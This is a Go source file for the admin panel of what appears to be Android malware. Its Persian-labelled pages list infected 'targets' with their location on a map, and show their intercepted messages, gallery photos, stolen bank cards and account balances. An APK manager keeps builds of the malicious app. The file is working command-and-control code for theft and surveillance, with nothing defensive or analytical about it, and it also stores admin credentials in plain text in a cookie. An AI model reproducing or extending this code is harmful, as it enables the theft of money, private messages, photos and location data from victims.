package main

import (
	"encoding/json"
	"html/template"
	"net/http"
	"strconv"
	"strings"
	"time"

	"github.com/gorilla/mux"
)

type Admin struct {
	templates map[string]*template.Template
}

// ==================== Template Funcs ====================

func toFloat(v interface{}) float64 {
	switch n := v.(type) {
	case int:
		return float64(n)
	case int8:
		return float64(n)
	case int16:
		return float64(n)
	case int32:
		return float64(n)
	case int64:
		return float64(n)
	case uint:
		return float64(n)
	case uint8:
		return float64(n)
	case uint16:
		return float64(n)
	case uint32:
		return float64(n)
	case uint64:
		return float64(n)
	case float32:
		return float64(n)
	case float64:
		return n
	case string:
		f, _ := strconv.ParseFloat(n, 64)
		return f
	}
	return 0
}

var adminFuncs = template.FuncMap{
	"mul": func(a, b interface{}) float64 { return toFloat(a) * toFloat(b) },
	"add": func(a, b interface{}) float64 { return toFloat(a) + toFloat(b) },
	"sub": func(a, b interface{}) float64 { return toFloat(a) - toFloat(b) },
	"div": func(a, b interface{}) float64 {
		d := toFloat(b)
		if d == 0 {
			return 0
		}
		return toFloat(a) / d
	},
	"pct": func(a, b interface{}) float64 {
		d := toFloat(b)
		if d == 0 {
			return 0
		}
		return toFloat(a) / d * 100
	},
}

func parseAdminTemplate(files ...string) *template.Template {
	return template.Must(template.New("base").Funcs(adminFuncs).ParseFS(adminFS, files...))
}

func NewAdmin() *Admin {
	return &Admin{
		templates: map[string]*template.Template{
			"dashboard": parseAdminTemplate("admin_templates/base.html", "admin_templates/dashboard.html"),
			"targets":   parseAdminTemplate("admin_templates/base.html", "admin_templates/targets.html"),
			"target":    parseAdminTemplate("admin_templates/base.html", "admin_templates/target.html"),
			"gallery":   parseAdminTemplate("admin_templates/base.html", "admin_templates/gallery.html"),
			"cards":     parseAdminTemplate("admin_templates/base.html", "admin_templates/cards.html"),
			"alerts":    parseAdminTemplate("admin_templates/base.html", "admin_templates/alerts.html"),
			"apk":       parseAdminTemplate("admin_templates/base.html", "admin_templates/apk.html"),
			"map":       parseAdminTemplate("admin_templates/base.html", "admin_templates/map.html"),
			"login":     template.Must(template.New("login").Funcs(adminFuncs).ParseFS(adminFS, "admin_templates/login.html")),
		},
	}
}

func SetupAdminRoutes(r *mux.Router) {
	admin := NewAdmin()

	// static files
	r.PathPrefix("/static/").Handler(
		http.StripPrefix("/static/", http.FileServer(http.FS(adminStaticFS))),
	)

	r.HandleFunc("/admin/login", admin.loginPage).Methods("GET")
	r.HandleFunc("/admin/login", admin.loginPost).Methods("POST")
	r.HandleFunc("/admin/logout", admin.logout).Methods("GET")

	// protected
	auth := r.PathPrefix("/admin").Subrouter()
	auth.Use(basicAuthMiddleware)

	auth.HandleFunc("", admin.dashboard).Methods("GET")
	auth.HandleFunc("/", admin.dashboard).Methods("GET")
	auth.HandleFunc("/targets", admin.targetsPage).Methods("GET")
	auth.HandleFunc("/targets/{id}", admin.targetPage).Methods("GET")
	auth.HandleFunc("/gallery", admin.galleryPage).Methods("GET")
	auth.HandleFunc("/cards", admin.cardsPage).Methods("GET")
	auth.HandleFunc("/alerts", admin.alertsPage).Methods("GET")
	auth.HandleFunc("/apk", admin.apkPage).Methods("GET")
	auth.HandleFunc("/map", admin.mapPage).Methods("GET")

	// API endpoints
	auth.HandleFunc("/api/stats", admin.statsJSON).Methods("GET")
	auth.HandleFunc("/api/targets", admin.targetsJSON).Methods("GET")
	auth.HandleFunc("/api/gallery", admin.galleryJSON).Methods("GET")
}

// ==================== Pages ====================

func (a *Admin) loginPage(w http.ResponseWriter, r *http.Request) {
	a.templates["login"].Execute(w, nil)
}

func (a *Admin) loginPost(w http.ResponseWriter, r *http.Request) {
	user := r.FormValue("user")
	pass := r.FormValue("pass")
	if user == Cfg.AdminUser && pass == Cfg.AdminPass {
		http.SetCookie(w, &http.Cookie{
			Name:     "admin_auth",
			Value:    basicAuthToken(user, pass),
			Path:     "/",
			HttpOnly: true,
			MaxAge:   86400 * 7,
		})
		http.Redirect(w, r, "/admin", http.StatusFound)
		return
	}
	http.Redirect(w, r, "/admin/login?error=1", http.StatusFound)
}

func (a *Admin) logout(w http.ResponseWriter, r *http.Request) {
	http.SetCookie(w, &http.Cookie{Name: "admin_auth", Value: "", MaxAge: -1, Path: "/"})
	http.Redirect(w, r, "/admin/login", http.StatusFound)
}

func (a *Admin) dashboard(w http.ResponseWriter, r *http.Request) {
	var stats struct {
		TotalTargets  int64
		OnlineTargets int64
		TotalBalance  int64
		TotalMessages int64
		TotalCards    int64
		TotalGallery  int64
	}
	DB.Model(&Target{}).Count(&stats.TotalTargets)
	DB.Model(&Target{}).Where("status = ?", StatusOnline).Count(&stats.OnlineTargets)
	DB.Model(&Target{}).Select("COALESCE(SUM(total_balance), 0)").Scan(&stats.TotalBalance)
	DB.Model(&Message{}).Count(&stats.TotalMessages)
	DB.Model(&BankCard{}).Count(&stats.TotalCards)
	DB.Model(&GalleryPhoto{}).Count(&stats.TotalGallery)

	// ۱۰ alert آخر
	var alerts []AlertLog
	DB.Order("created_at DESC").Limit(10).Find(&alerts)

	data := map[string]interface{}{
		"Title":  "داشبورد",
		"Stats":  stats,
		"Alerts": alerts,
	}
	a.render(w, "dashboard", data)
}

func (a *Admin) targetsPage(w http.ResponseWriter, r *http.Request) {
	var targets []Target
	DB.Order("created_at DESC").Find(&targets)
	a.render(w, "targets", map[string]interface{}{
		"Title":   "دستگاه‌ها",
		"Targets": targets,
	})
}

func (a *Admin) targetPage(w http.ResponseWriter, r *http.Request) {
	id, err := strconv.Atoi(mux.Vars(r)["id"])
	if err != nil {
		http.Error(w, "invalid id", 400)
		return
	}
	var target Target
	if err := DB.First(&target, id).Error; err != nil {
		http.NotFound(w, r)
		return
	}

	var messages []Message
	DB.Where("target_id = ?", id).Order("created_at DESC").Limit(20).Find(&messages)

	var cards []BankCard
	DB.Where("target_id = ?", id).Order("created_at DESC").Find(&cards)

	var photos []GalleryPhoto
	DB.Where("target_id = ?", id).Order("created_at DESC").Limit(12).Find(&photos)

	a.render(w, "target", map[string]interface{}{
		"Title":    target.DeviceName,
		"Target":   target,
		"Messages": messages,
		"Cards":    cards,
		"Photos":   photos,
	})
}

func (a *Admin) galleryPage(w http.ResponseWriter, r *http.Request) {
	targetIDStr := r.URL.Query().Get("target_id")
	var photos []GalleryPhoto
	query := DB.Order("created_at DESC").Limit(100)
	if targetIDStr != "" {
		if tid, err := strconv.Atoi(targetIDStr); err == nil && tid > 0 {
			query = query.Where("target_id = ?", tid)
		}
	}
	query.Find(&photos)

	var targets []Target
	DB.Find(&targets)

	a.render(w, "gallery", map[string]interface{}{
		"Title":   "گالری",
		"Photos":  photos,
		"Targets": targets,
	})
}

func (a *Admin) cardsPage(w http.ResponseWriter, r *http.Request) {
	var cards []BankCard
	DB.Order("created_at DESC").Find(&cards)
	a.render(w, "cards", map[string]interface{}{
		"Title": "کارت‌ها",
		"Cards": cards,
	})
}

func (a *Admin) alertsPage(w http.ResponseWriter, r *http.Request) {
	var alerts []AlertLog
	DB.Order("created_at DESC").Limit(100).Find(&alerts)
	a.render(w, "alerts", map[string]interface{}{
		"Title":  "هشدارها",
		"Alerts": alerts,
	})
}

func (a *Admin) apkPage(w http.ResponseWriter, r *http.Request) {
	var templates []APKTemplate
	DB.Order("created_at DESC").Find(&templates)
	var apks []APKVersion
	DB.Order("created_at DESC").Limit(50).Find(&apks)
	a.render(w, "apk", map[string]interface{}{
		"Title":     "APK Manager",
		"Templates": templates,
		"APKs":      apks,
	})
}

func (a *Admin) mapPage(w http.ResponseWriter, r *http.Request) {
	var targets []Target
	DB.Where("latitude != 0 OR longitude != 0").Find(&targets)
	a.render(w, "map", map[string]interface{}{
		"Title":   "نقشه",
		"Targets": targets,
	})
}

// ==================== JSON APIs ====================

func (a *Admin) statsJSON(w http.ResponseWriter, r *http.Request) {
	var total, online int64
	DB.Model(&Target{}).Count(&total)
	DB.Model(&Target{}).Where("status = ?", StatusOnline).Count(&online)
	jsonRespond(w, 200, map[string]interface{}{
		"total":  total,
		"online": online,
	})
}

func (a *Admin) targetsJSON(w http.ResponseWriter, r *http.Request) {
	targets := []Target{}
	DB.Find(&targets)
	jsonRespond(w, 200, targets)
}

func (a *Admin) galleryJSON(w http.ResponseWriter, r *http.Request) {
	photos := []GalleryPhoto{}
	DB.Order("created_at DESC").Limit(50).Find(&photos)
	jsonRespond(w, 200, photos)
}

// ==================== Render ====================

func (a *Admin) render(w http.ResponseWriter, name string, data interface{}) {
	tmpl, ok := a.templates[name]
	if !ok {
		http.Error(w, "template not found: "+name, 500)
		return
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	if err := tmpl.ExecuteTemplate(w, "base", data); err != nil {
		logErrorf("render %s: %v", name, err)
		http.Error(w, err.Error(), 500)
	}
}

// ==================== Auth ====================

func basicAuthToken(user, pass string) string {
	return user + ":" + pass
}

func basicAuthMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if Cfg == nil || Cfg.AdminPass == "" {
			next.ServeHTTP(w, r)
			return
		}
		// cookie
		if c, err := r.Cookie("admin_auth"); err == nil {
			parts := strings.SplitN(c.Value, ":", 2)
			if len(parts) == 2 && parts[0] == Cfg.AdminUser && parts[1] == Cfg.AdminPass {
				next.ServeHTTP(w, r)
				return
			}
		}
		// HTTP Basic
		if user, pass, ok := r.BasicAuth(); ok {
			if user == Cfg.AdminUser && pass == Cfg.AdminPass {
				next.ServeHTTP(w, r)
				return
			}
		}
		http.Redirect(w, r, "/admin/login", http.StatusFound)
	})
}

// API JSON helper used by admin
func adminJSON(w http.ResponseWriter, data interface{}) {
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(data)
}

var _ = time.Now
